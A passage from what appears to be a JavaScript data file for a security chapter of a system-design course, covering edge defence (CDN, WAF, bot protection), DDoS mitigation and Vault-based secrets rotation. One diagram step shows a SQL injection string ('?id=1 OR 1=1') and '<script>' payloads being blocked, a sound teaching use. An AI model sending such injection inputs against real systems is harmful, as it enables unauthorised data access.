        { type: 'p', text: '**VPNs** create an encrypted tunnel into a private network. *Site-to-site* VPNs connect an office or on-prem data centre to a cloud VPC; *client* VPNs let employees reach internal tools. VPNs grant network-level access (once in, you can reach a lot), which is why zero-trust access proxies (per-app, identity-aware, e.g. Cloudflare Access, Tailscale, IAP) are replacing them for employee access.' },
        {
          type: 'iso',
          scene: {
            title: 'Layered edge defence: CDN, WAF, bot checks, firewalls',
            nodes: [
              { id: 'usr', kind: 'user', x: 0, y: 0.4, label: 'Real users', desc: 'Normal customers on browsers and phones.' },
              { id: 'bot', kind: 'user', x: 0, y: 3.6, label: 'Botnet', color: 'red', desc: 'Thousands of hijacked devices sending floods, exploits and credential-stuffing attempts.' },
              { id: 'edge', kind: 'cdn', x: 2.6, y: 2, label: 'Edge / CDN', sub: 'anycast', desc: 'Cloudflare / CloudFront / Akamai PoPs in hundreds of cities. Anycast spreads attack traffic across all of them; L3/L4 floods are scrubbed here.' },
              { id: 'waf', kind: 'firewall', x: 5, y: 2, label: 'WAF', sub: 'OWASP rules', color: 'orange', desc: 'Web application firewall: inspects HTTP requests and blocks known attack patterns (SQLi, XSS, bad bots) and applies rate limits.' },
              { id: 'app', kind: 'server', x: 7.4, y: 2, label: 'App servers', desc: 'Only accept 443 from the WAF / load balancer. Never directly reachable from the internet.' },
              { id: 'db', kind: 'db', x: 7.4, y: 4.6, label: 'Database', desc: 'In a private subnet. Security group allows 5432 only from the app servers.' },
            ],
            zones: [{ id: 'priv', x: 6.4, y: 0.8, w: 2.2, d: 5, label: 'Private subnets', color: 'slate' }],
            edges: [{ from: 'usr', to: 'edge' }, { from: 'bot', to: 'edge' }, { from: 'edge', to: 'waf' }, { from: 'waf', to: 'app' }, { from: 'app', to: 'db' }],
            steps: [
              { title: 'Normal path', text: 'Users reach the nearest edge location, which serves cached content and forwards the rest through the WAF to the app.', flows: [{ from: 'usr', to: 'edge' }, { from: 'edge', to: 'waf' }, { from: 'waf', to: 'app' }, { from: 'app', to: 'db' }] },
              { title: 'Volumetric DDoS', text: 'The botnet sends 2 Tbps of junk (SYN and UDP floods). Anycast splits it across hundreds of PoPs, each drops it at line rate. Your origin never sees it.', flows: [{ from: 'bot', to: 'edge', label: '2 Tbps', color: 'red', speed: 0.7 }, { from: 'usr', to: 'edge' }], badges: [{ node: 'edge', text: 'absorbed', tone: 'good' }, { node: 'app', text: 'normal load', tone: 'good' }] },
              { title: 'Application attack', text: 'Some bots send real HTTP requests carrying `?id=1 OR 1=1` and `<script>` payloads. The WAF’s managed rules match them and return `403`.', flows: [{ from: 'bot', to: 'edge', label: '?id=1 OR 1=1', color: 'red' }, { from: 'edge', to: 'waf', color: 'red' }], badges: [{ node: 'waf', text: '403 blocked', tone: 'good' }], focus: ['bot', 'edge', 'waf'] },
              { title: 'Bot protection', text: 'A credential-stuffing run tries leaked passwords on `/login`. Bot scoring (TLS fingerprint, behaviour, IP reputation), a JS challenge and per-IP rate limits stop it without bothering real users.', flows: [{ from: 'bot', to: 'edge', label: 'POST /login ×10k', color: 'red' }], badges: [{ node: 'edge', text: 'bot score 2/100 → challenge', tone: 'warn' }, { node: 'usr', text: 'unaffected', tone: 'good' }] },
              { title: 'Firewalls behind it all', text: 'Even if an attacker learns the origin IP, security groups only accept traffic from the WAF/LB, and the DB only from the app tier. Each layer assumes the one in front might fail.', flows: [{ from: 'bot', to: 'app', label: 'direct :443', color: 'red' }], badges: [{ node: 'app', text: 'SG: deny', tone: 'good' }, { node: 'db', text: '5432 from app only', tone: 'info' }] },
            ],
          },
        },
        { type: 'p', text: '**DDoS mitigation** depends on the layer. *Volumetric* (L3/L4) floods are absorbed by capacity: anycast CDNs and cloud shields (AWS Shield, Cloudflare). *Protocol* attacks (SYN floods) are handled by SYN cookies and scrubbing. *Application* (L7) floods look like real requests, so you need caching, rate limits, WAF rules and autoscaling, plus the load shedding from the Reliability chapter.' },
        { type: 'p', text: 'A **WAF (web application firewall)** understands HTTP. It applies managed rule sets (OWASP Core Rule Set), custom rules (“block `/admin` from outside the office IPs”), geo-blocking and rate limits. It is a safety net that buys time when a new vulnerability drops, not a replacement for fixing your code. **Bot protection** separates humans from scripts using fingerprints, behaviour, reputation and challenges, while letting good bots (search engines) through; it matters most for login, signup, checkout and scraping-sensitive pages.' },
      ],
    },
    {
      title: 'Secrets',
      subtopics: ['Vaults', 'Rotation'],
      blocks: [
        { type: 'p', text: 'Secrets are DB passwords, API keys, signing keys and certificates. The classic failures: secrets committed to Git (bots scan GitHub within minutes), shared across every service and environment, never rotated, and readable by everyone with server access. A **vault** (HashiCorp Vault, AWS Secrets Manager, GCP Secret Manager, Azure Key Vault) stores secrets encrypted, hands them out only to authenticated workloads under policy, logs every read, and can **generate short-lived secrets on demand**.' },
        {
          type: 'iso',
          scene: {
            title: 'Dynamic database credentials with Vault',
            caption: 'Instead of one password forever, every pod gets its own credentials that expire.',
            nodes: [
              { id: 'git', kind: 'code', x: 0, y: -0.6, label: 'Git repo', desc: 'Where secrets should never be. Once committed, assume it is leaked forever (history, forks, CI logs).' },
              { id: 'app', kind: 'server', x: 0, y: 2.4, label: 'App pod', sub: 'Vault agent', desc: 'Runs with a Kubernetes service account. A Vault agent sidecar logs in, fetches secrets and renews them.' },
              { id: 'v', kind: 'lock', x: 2.8, y: 2.4, label: 'Vault', color: 'purple', desc: 'Authenticates workloads (Kubernetes, IAM, OIDC), checks policy, issues secrets with a lease (TTL), and logs every access.' },
              { id: 'db', kind: 'db', x: 5.4, y: 2.4, label: 'Postgres', desc: 'Vault has an admin connection to create and drop short-lived database users.' },
              { id: 'aud', kind: 'doc', x: 5.4, y: 5, label: 'Audit log', color: 'slate', desc: 'Every secret read, issued and revoked, with the identity that did it.' },
            ],
            edges: [{ from: 'git', to: 'app', dashed: true }, { from: 'app', to: 'v' }, { from: 'v', to: 'db' }, { from: 'app', to: 'db' }, { from: 'v', to: 'aud', dashed: true }],
            steps: [
              { title: 'The anti-pattern', text: '`DB_PASSWORD=hunter2` in a committed `.env`: shared by every service, never rotated, and visible to anyone who ever cloned the repo.', flows: [{ from: 'git', to: 'app', label: 'DB_PASSWORD=hunter2', color: 'red' }], badges: [{ node: 'git', text: 'leaked forever', tone: 'bad' }], focus: ['git', 'app'] },
              { title: 'Log in with workload identity', text: 'The pod proves who it is with its Kubernetes service-account token (or cloud IAM role). No secret is needed to get secrets, which solves the “secret zero” problem.', flows: [{ from: 'app', to: 'v', label: 'login (k8s SA token)' }, { from: 'v', to: 'app', label: 'Vault token' }], badges: [{ node: 'v', text: 'policy: orders-ro', tone: 'info' }] },
              { title: 'Dynamic secret', text: 'Vault creates a brand-new DB user just for this pod, valid for 1 hour, and returns its username and password.', flows: [{ from: 'v', to: 'db', label: 'CREATE ROLE v-orders-x7 VALID UNTIL +1h' }, { from: 'v', to: 'app', label: 'user/pass, ttl=1h' }, { from: 'v', to: 'aud', label: 'issued' }], focus: ['app', 'v', 'db', 'aud'] },
              { title: 'Use it', text: 'The app connects with its own credentials. In DB logs, every connection now maps to one specific pod.', flows: [{ from: 'app', to: 'db', label: 'connect v-orders-x7', color: 'green' }], focus: ['app', 'db'] },
              { title: 'Automatic rotation', text: 'Before the lease expires, the agent gets fresh credentials and the app reloads its pool. Vault drops the old DB user. Rotation happens hourly with nobody involved.', flows: [{ from: 'app', to: 'v', label: 'renew / new lease' }, { from: 'v', to: 'db', label: 'DROP ROLE v-orders-x7' }], badges: [{ node: 'db', text: 'old user dropped', tone: 'good' }] },
              { title: 'Respond to a leak', text: 'Suspect a pod was compromised? Revoke its lease: the credentials die instantly, and the audit log shows exactly what it read.', flows: [{ from: 'v', to: 'db', label: 'revoke lease', color: 'red' }], badges: [{ node: 'v', text: 'revoked', tone: 'warn' }, { node: 'aud', text: 'who read what', tone: 'info' }], focus: ['v', 'db', 'aud'] },
            ],
          },
        },
        { type: 'p', text: '**Rotation** means replacing secrets regularly and on demand, so a leaked secret has a short shelf life. To rotate without downtime, support **two valid secrets at once**: create the new one, roll it out to all consumers, then revoke the old one. Dynamic secrets (above) make rotation automatic; for static secrets like third-party API keys, use the vault’s scheduled rotation and make apps re-read secrets instead of caching them forever.' },
        { type: 'code', lang: 'yaml', title: 'secret scanning in CI', code: `
# .github/workflows/secrets.yml: fail the build if a secret is committed
- uses: gitleaks/gitleaks-action@v2
  env:
    GITLEAKS_ENABLE_COMMENTS: true` },
        { type: 'callout', tone: 'sde', text: 'If a secret ever lands in Git, rotate it first, then clean history. Deleting the commit does not un-leak it.' },
      ],
    },
  ],
  sde: [
    'In every design doc, add a short threat model: entry points, trust boundaries, what data is sensitive, and how each of AuthN, AuthZ, encryption and secrets is handled.',
    'Use the company IdP (OIDC) for login and short-lived access tokens; never roll your own password storage, and if you must, use Argon2id or bcrypt.',
    'Centralise authorisation in one `check(subject, action, resource)` path with default deny, and review every new endpoint for “can user A access user B’s object?”.',
    'In code review, flag string-built SQL, `dangerouslySetInnerHTML`, URL fetches from user input (SSRF), wildcard CORS with credentials, and secrets or PII in logs.',
    'Pull secrets from the vault at runtime with workload identity; add secret scanning to CI and rotate immediately on any leak.',
    'Turn on TLS everywhere (including service-to-service and DB connections) and encryption at rest; use KMS envelope encryption or tokenization for the most sensitive fields.',
    'Put public services behind the CDN/WAF with rate limits on login and signup, and keep origins and databases in private subnets with tight security groups.',
    'Make sure security-relevant actions write to the audit log, so incident responders can answer “who did what, when?”.',
  ],
  project: 'Threat-model your URL shortener and list mitigations.',
  tools: 'OWASP cheat sheets',
};

export default chapter;
